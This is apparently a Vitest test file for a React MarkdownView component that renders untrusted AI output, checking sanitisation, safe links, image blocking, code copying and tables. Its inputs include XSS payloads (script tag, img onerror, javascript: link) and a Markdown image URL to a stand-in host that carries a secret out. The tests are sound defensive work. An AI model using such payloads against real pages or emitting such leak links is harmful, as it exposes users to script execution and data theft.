import { describe, expect, it, vi } from 'vitest';
import { fireEvent, render, screen, waitFor } from '@testing-library/react';
import { MarkdownView } from './MarkdownView';

describe('MarkdownView (untrusted AI output)', () => {
  it('never renders raw HTML or scripts', () => {
    const { container } = render(
      <MarkdownView text={'Hi <script>window.__pwned = 1</script><img src=x onerror="alert(1)"><b>bold?</b>'} />,
    );
    expect(container.querySelector('script')).toBeNull();
    expect(container.querySelector('[onerror]')).toBeNull();
    expect(container.querySelector('b')).toBeNull();
    expect(window.__pwned).toBeUndefined();
  });

  it('drops javascript: links and opens safe links without opener access', () => {
    render(<MarkdownView text={'[bad](javascript:alert(1)) and [good](https://example.com)'} />);
    const bad = screen.getByText('bad').closest('a');
    expect(bad.getAttribute('href') || '').not.toMatch(/javascript/i);
    const good = screen.getByRole('link', { name: 'good' });
    expect(good).toHaveProperty('href', 'https://example.com/');
    expect(good.getAttribute('rel')).toContain('noopener');
    expect(good.getAttribute('target')).toBe('_blank');
  });

  it('does not load Markdown images (no third-party requests)', () => {
    const { container } = render(<MarkdownView text={'![leak](https://evil.example/collect?code=secret)'} />);
    expect(container.querySelector('img')).toBeNull();
    expect(screen.getByText('[image: leak]')).toBeTruthy();
  });

  it('highlights fenced code and copies the raw code', async () => {
    const writeText = vi.fn().mockResolvedValue();
    Object.defineProperty(window, 'isSecureContext', { value: true, configurable: true });
    Object.defineProperty(navigator, 'clipboard', { value: { writeText }, configurable: true });

    const { container } = render(<MarkdownView text={'```python\ndef f(x):\n    return x  # done\n```'} />);
    expect(container.querySelector('.token.keyword')?.textContent).toBe('def');
    expect(container.querySelector('.token.comment')?.textContent).toBe('# done');

    fireEvent.click(screen.getByRole('button', { name: 'Copy python code' }));
    await waitFor(() => expect(writeText).toHaveBeenCalledWith('def f(x):\n    return x  # done'));
    expect(await screen.findByRole('button', { name: 'Code copied' })).toBeTruthy();
  });

  it('renders GFM tables', () => {
    const { container } = render(<MarkdownView text={'| a | b |\n| - | - |\n| 1 | 2 |'} />);
    expect(container.querySelectorAll('td')).toHaveLength(2);
  });
});
